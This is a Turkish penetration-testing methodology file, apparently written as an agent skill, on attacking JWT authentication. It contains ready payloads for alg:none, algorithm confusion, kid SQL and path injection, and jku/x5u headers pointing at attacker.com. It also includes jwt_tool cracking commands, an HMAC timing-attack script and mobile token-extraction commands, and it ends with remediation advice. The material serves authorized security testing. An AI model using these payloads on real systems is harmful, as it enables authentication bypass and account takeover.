---
name: offensive-jwt
description: "Sızma testi uzmanları için JWT saldırı metodolojisi. Kapsam: algoritma karışıklığı (alg:none, RS256→HS256), zayıf HMAC secret brute force, kid parametresi enjeksiyonu (SQLi, path traversal), jku/x5u/jwk header enjeksiyonu, JWKS cache poisoning, JWS/JWE karışıklığı, timing attack'ler ve mobil JWT saklama çıkarma. JWT tabanlı kimlik doğrulamayı test etmek için, token manipülasyonuyla auth bypass avı için veya web/mobil uygulamalarda JWT implementasyon güvenliğini değerlendirmek için kullan."
---

## Genel Bakış

Ofansif güvenlik çalışmaları için kapsamlı JWT saldırı checklist'i. Adımları sırayla izle; her tekniği mevcut hedef bağlamına uyarla ve tamamlanan maddeleri takip et.

## Hızlı Referans: Kontrol Edilecek Yapılandırma Hataları

- Algoritma `none` ayarlı — imza doğrulaması tamamen atlanıyor
- `RSA` ve `HMAC` arasında algoritma geçişi (confusion saldırısı)
- Zayıf veya tahmin edilebilir HMAC secret (brute force olabilir)
- `kid`, `jku`, `jwk`, `x5u` header parametreleri doğrulama olmadan kabul ediliyor
- Süresi dolmuş veya bozulmuş token'lar sunucuda kabul ediliyor
- Hassas veri payload'da şifrelenmemiş tutuluyor

Faydalı araç: [JWT Tool](https://github.com/ticarpi/jwt_tool)

## Mekanizmalar

JWT'ler (RFC 7519) üç Base64URL kodlu parçadan oluşur: `header.payload.signature`.

**İmza algoritmaları:**

| Algoritma | Tür | Notlar |
|-----------|------|-------|
| HS256/384/512 | Simetrik HMAC | Paylaşımlı secret; confusion hedefi |
| RS256/384/512 | Asimetrik RSA | Public key, HMAC secret olarak kötüye kullanılabilir |
| ES256/384/512 | Asimetrik ECDSA | |
| PS256/384/512 | RSASSA-PSS | |
| EdDSA (Ed25519/Ed448) | Asimetrik | |
| none | İmzasız | Kritik düzeyde güvensiz |

**Ek tuzaklar:**
- JWS/JWE karışıklığı: sunucu, imzalı (JWS) beklenirken şifreli token'ı (JWE) kabul ediyor veya beklenmeyen `typ`/`cty` durumunda fail-open yapıyor
- JWKS alımı: `jku`/`x5u` üzerinden SSRF, güvenli olmayan TLS, zehirlenmiş key cache, `kid` çakışmaları
- Token binding (DPoP, mTLS): yanlış uygulandığında başka istemcilerden replay'a izin verir

## Hunt: JWT Kullanımını Belirleme

1. Tüm isteklerde `Authorization: Bearer <token>` header'larını kontrol et
2. JWT yapısı içeren cookie'lere bak (`eyJ...`)
3. Tarayıcının local/session storage'ını incele
4. Token'ı jwt.io'da veya BurpSuite JWT eklentisiyle decode et — claim'leri ve header parametrelerini incele
5. Header'daki `kid`, `jku`, `jwk`, `x5u` alanlarını not et — bunlar saldırı yüzeyleridir

## Zafiyet Haritası

```
JWT Vulnerabilities
├── Algorithm Bypass
│   ├── alg:none attack
│   └── RS256→HS256 confusion (public key as HMAC secret)
├── Weak Secret Key → Brute force
├── kid Parameter Injection
│   ├── SQL injection via kid
│   └── Path traversal via kid
├── Header Injection
│   ├── jwk (inline fake key)
│   ├── jku/x5u (remote attacker-controlled JWKS)
│   └── JWKS cache poisoning
└── Missing / Broken Validation
    ├── No signature check
    ├── Expired tokens accepted
    └── iss/aud/exp not validated
```

## Zafiyetler

### Algoritma Zafiyetleri

- **alg:none** — Bazı kütüphaneler `alg` `none` veya bir harf varyantı (`None`, `NONE`, `nOnE`) olduğunda imza doğrulamasını devre dışı bırakır
- **Algorithm Confusion (RS256→HS256)** — Saldırgan `alg`'yi HS256'ya çevirdiğinde sunucu RSA public key'ini HMAC secret olarak kullanır; saldırgan token'ı public key ile yeniden imzalar
- **Key ID (`kid`) Manipülasyonu** — `kid` üzerinden yanlış key yüklemek veya dosya yolu / SQL enjekte etmek; sıkı lookup dayat

### İmza Zafiyetleri

- **Zayıf HMAC Secret'ları** — Sözlük veya hashcat ile brute-force edilebilir
- **İmza Doğrulaması Eksik** — Token hiçbir doğrulamasız kabul ediliyor
- **Bozuk Doğrulama** — İmza kontrol mantığındaki implementasyon hataları

### Implementasyon Sorunları

- **Eksik Claim Doğrulaması** — `exp`, `nbf`, `aud`, `iss` doğrulanmıyor
- **Yetersiz Entropi** — Tahmin edilebilir JWT ID'leri veya token'lar
- **Son Geçerlilik Yok** — Token'lar süresiz geçerli
- **Güvensiz Taşıma** — Token HTTP üzerinden gönderiliyor
- **Debug Sızıntısı** — Ayrıntılı hata mesajları implementasyonu ele veriyor

### Header Enjeksiyon Saldırıları

- **JWK Enjeksiyonu** — `jwk` header'ı aracılığıyla saldırgan kontrolünde özel bir public key gönder
- **JKU Manipülasyonu** — `jku` (JWK Set URL) değerini saldırgan kontrolündeki JWKS endpoint'ine yönlendir
- **x5u Kötüye Kullanımı** — Güvenilmeyen X.509 key URL'ini yükle; gevşek TLS doğrulamasını veya open redirect'leri istismar et
- **JWKS Cache Poisoning** — `kid` çakışmaları veya yanıt header manipülasyonuyla cache'leri saldırgan key'lerini kabul etmeye zorla
- **`crit` Header'ının İstismarı** — Sunucu bilinmeyen critical parametreleri yok sayıyor; bypass mümkün

### Bilgi Sızıntısı

- Hassas veri (PII, credential'lar, oturum detayları) payload'da şifresiz tutuluyor
- Claim'ler üzerinden iç servis/backend bilgisi sızıyor

## Ek Saldırı Vektörleri

### Mobil Uygulamada JWT Saklama

**Android:**
- `SharedPreferences`: World-readable olup olmadığını kontrol et; konum `/data/data/<package>/shared_prefs/`
- Keystore çıkarma: cihazı root'la veya uygulamayı istismar et
- Yedek çıkarma: `adb backup -f backup.ab <package>` (`allowBackup=true` ise)
- Araçlar: Frida, objection, MobSF

**iOS:**
- Keychain: `kSecAttrAccessible` kontrol et — `kSecAttrAccessibleAlways` güvensizdir
- iTunes/iCloud yedek çıkarma: şifrelenmemiş yedekler Keychain'i ele verir
- Jailbreak + Keychain-Dumper ile tam çıkarma
- Araçlar: Frida, objection, idb

**React Native / Hibrit:**
- `AsyncStorage` düz metin olarak saklanır (Android SQLite DB, iOS plist); varsayılan olarak şifreleme yok

```bash
# Android — check SharedPreferences
adb shell "run-as com.target.app cat /data/data/com.target.app/shared_prefs/auth.xml"

# iOS — extract from backup
idevicebackup2 backup --full /path/to/backup
# Use plist/sqlite tools to extract JWT
```

### JWT Confusion Saldırıları

- **SAML-JWT Confusion** — Uygulama hem SAML hem JWT kabul ediyor; SAML beklenirken JWT gönder (veya tersini) ve zayıf doğrulama yolunu istismar et
- **API Key-JWT Confusion** — API key beklenirken JWT gönder (ve tersini) test et
- **Session Cookie-JWT Hibrit** — Geçerli session cookie ile süresi dolmuş JWT'yi test et; session'a JWT claim'lerini enjekte et
- **OAuth Token Confusion** — Opaque access token bekleyen resource server'a ID token (JWT) gönder

```bash
# Try API key where JWT expected
curl -H "Authorization: Bearer <api_key>" https://api.target/resource

# Try JWT where API key expected
curl -H "X-API-Key: <jwt_token>" https://api.target/resource
```

### HMAC'e Karşı Timing Saldırıları

Sabit zamanlı olmayan karşılaştırma, yanıt süresi farklarıyla HMAC secret'ını harf harf sızdırır.

```python
import requests, time

def time_request(signature):
    start = time.perf_counter()
    r = requests.get('https://target/api',
                     headers={'Authorization': f'Bearer header.payload.{signature}'})
    return time.perf_counter() - start

# Brute-force first byte — longer response time indicates correct byte
for byte in range(256):
    sig = bytes([byte]) + b'\x00' * 31
    t = time_request(sig.hex())
```

### URL Parametrelerinde JWT

- GET URL'lerindeki token'lar sunucu loglarına, proxy loglarına, tarayıcı geçmişine girer
- `Referer` header'ı aracılığıyla harici sitelere sızar; CDN/cache logları token'ları kalıcı tutabilir

```bash
curl "https://api.target/resource?token=eyJ..."
curl "https://api.target/resource?access_token=eyJ..."
curl "https://api.target/resource?jwt=eyJ..."
```

Token'lı geçmiş URL'ler için Wayback Machine'e bak; üçüncü taraf analitiklere giden `Referer` header'larını izle.

## Manuel Test Adımları

1. **Decode et ve İncele:**
   ```
   base64url_decode(header) . base64url_decode(payload) . signature
   ```

2. **`none` Algoritmasını Test Et** (tüm harf varyantlarını dene):
   ```
   {"alg":"none","typ":"JWT"}.payload.""
   {"alg":"None","typ":"JWT"}.payload.""
   {"alg":"NONE","typ":"JWT"}.payload.""
   {"alg":"nOnE","typ":"JWT"}.payload.""
   ```

3. **Algorithm Confusion (RS256→HS256):**
   ```
   # Re-sign with RSA public key used as HMAC secret
   {"alg":"HS256","typ":"JWT","kid":"expected-key"}.payload.<re-signed-with-public-key-as-secret>
   ```

4. **`kid` Parametre Saldırıları:**
   ```
   {"alg":"HS256","typ":"JWT","kid":"../../../../dev/null"}
   {"alg":"HS256","typ":"JWT","kid":"file:///dev/null"}
   {"alg":"HS256","typ":"JWT","kid":"' OR 1=1 --"}
   ```

5. **JWK/JKU Enjeksiyonu:**
   ```
   {"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","e":"AQAB","kid":"attacker-key","n":"..."}}
   {"alg":"RS256","typ":"JWT","jku":"https://attacker.com/jwks.json"}
   ```

6. **x5u / crit Ele Alışı:**
   ```
   {"alg":"RS256","typ":"JWT","x5u":"https://attacker.com/cert.pem"}
   {"alg":"RS256","typ":"JWT","crit":["exp"],"exp":null}
   ```

7. **HMAC Secret Brute Force:**
   ```bash
   python3 jwt_tool.py <token> -C -d wordlist.txt
   ```

8. **Eksik Claim Doğrulamasını Test Et:**
   - `exp` (son geçerlilik) kaldır veya değiştir
   - `iss` (veren) veya `aud` (hedef kitle) değiştir
   - `iat` (veriliş anı) veya `nbf` (geçerlilik başlangıcı) değiştir

## JWT_Tool ile Otomatik Test

```bash
# Basic token inspection
python3 jwt_tool.py <token>

# Full vulnerability scan
python3 jwt_tool.py <token> -M all

# Targeted attacks
python3 jwt_tool.py <token> -X a     # Algorithm confusion
python3 jwt_tool.py <token> -X n     # Null/none signature
python3 jwt_tool.py <token> -X i     # Identity theft
python3 jwt_tool.py <token> -X k     # Key confusion

# Crack HMAC secret
python3 jwt_tool.py <token> -C -d wordlist.txt
```

**Diğer araçlar:**
- JWT.io — temel token inceleme ve hata ayıklama
- Burp Suite JWT Scanner / JWT Editor eklentisi — otomatik test ve token düzenleme
- jwtXploiter — gelişmiş JWT zafiyet taraması
- c-jwt-cracker — yüksek hızlı HMAC brute force (C implementasyonu)
- Frida, objection, MobSF — mobil JWT çıkarma

## Düzeltme Önerileri

- Kısa ömürlü access token kullan; refresh token'ları sık döndür
- `aud` (hedef kitle) ve `iss` (veren) claim'lerini her zaman doğrula
- `none` algoritmasını devre dışı bırak; algoritma düşürmelerini (downgrade) engelle; istemci/veren bazında `alg` sabitle
- Doğrulama için yüklenen key malzemesi `alg` ile uysun; uyuşmazlığı reddet
- Bilinmeyen `crit` header parametreli token'ları reddet
- JWKS'i sabitlenmiş TLS üzerinden doğrula; güvenilir alan adları dışında uzak `jku`/`x5u`'ya izin verme; `kid` benzersizliğiyle kısa TTL'li key cache
- Maksimum token uzunluğu dayat; gerektirmedikçe JWE sıkıştırmayı devre dışı bırak
- Erken iptal için `jti` anahtarlı sunucu tarafı deny-list tut
- DPoP token'ları (`typ:"dpop+jwt"`) için: kanıtın HTTP isteğine bağlandığını doğrula; tek kullanımlık nonce dayat
- Oturumları mümkün olduğunca cihaza bağla; refresh token'ları her kullanımda döndür
- Web'de `SameSite=Lax/Strict` HttpOnly cookie tercih et; access token için localStorage'dan kaçın

## Alternatifler ve Modern Hafifletmeler

- **PASETO** — algoritma el sıkışmasını tamamen kaldırır; confusion saldırılarını ortadan kaldırır
- **Macaroons** — zayıflatılabilir, caveat tabanlı delegation'a sahip bearer token'lar
- **DPoP ve mTLS** — token'ları istemciye bağlayarak replay'i engeller
